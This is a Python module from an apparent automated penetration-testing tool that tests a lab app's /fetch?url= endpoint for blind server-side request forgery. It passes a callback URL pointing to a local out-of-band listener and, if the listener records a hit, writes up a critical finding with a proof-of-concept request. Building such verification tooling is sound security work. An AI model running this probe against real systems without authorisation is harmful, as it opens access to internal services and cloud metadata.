"""
M02-02 (part) — Server-Side Request Forgery, verified out-of-band (M04-02).

We ask the target to fetch a unique URL that points back at our local OOB listener. If the
listener records a hit for our token, the SERVER made the request — deterministic proof of
blind SSRF, not an inference from an error string.

Target: /fetch?url=  (server-side urlopen in the lab app).
"""

from __future__ import annotations

from urllib.parse import urlencode

from ..verify.results import Candidate, Evidence, VerificationResult
from .base import AttackContext, AttackModule, token

_PATH = "/fetch"
_PARAM = "url"


class SsrfModule(AttackModule):
    name = "web_ssrf"
    vectors = ("ssrf",)

    def run(self, ctx: AttackContext) -> list[Candidate]:
        if ctx.oob is None:
            ctx.memory.note("SSRF: no OOB listener provided; skipping (cannot verify blind)")
            return []
        tok = token("ssrf")
        callback = ctx.oob.callback_url(tok)      # http://127.0.0.1:<port>/oob/<tok>  (in allowlist)
        url = f"{ctx.base_url.rstrip('/')}{_PATH}?{urlencode({_PARAM: callback})}"
        ctx.transport.get(url, stage="exploitation")

        if not ctx.oob.was_hit(tok):
            ctx.memory.note("SSRF: no OOB callback received; not proven")
            return []

        hits = ctx.oob.hits(tok)
        ctx.memory.note(f"SSRF proven: OOB listener received {len(hits)} callback(s)")
        vr = VerificationResult(
            proven=True,
            method="out-of-band callback (server-initiated request recorded by local OOB listener)",
            evidence=[Evidence(
                request=f"GET {url}",
                observation=f"server fetched our callback; OOB listener recorded hit(s): {hits}",
            )],
            detail="the target server made an outbound request to an attacker-chosen URL",
        )
        return [Candidate(
            vector="ssrf",
            asset_id=ctx.asset.asset_id,
            title=f"Server-Side Request Forgery in {_PATH} via '{_PARAM}'",
            description=(
                f"The '{_PARAM}' parameter causes {ctx.asset.hostname} to issue a server-side "
                f"HTTP request to an attacker-controlled URL, enabling access to internal "
                f"services and cloud metadata endpoints."
            ),
            cwe="CWE-918",
            stride="information_disclosure",
            mitre_attack_id="T1190",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
            cvss_score=9.3,
            severity="critical",
            poc=f"GET {url}\n(OOB callback = {callback}; listener recorded the hit)",
            verification=vr,
        )]
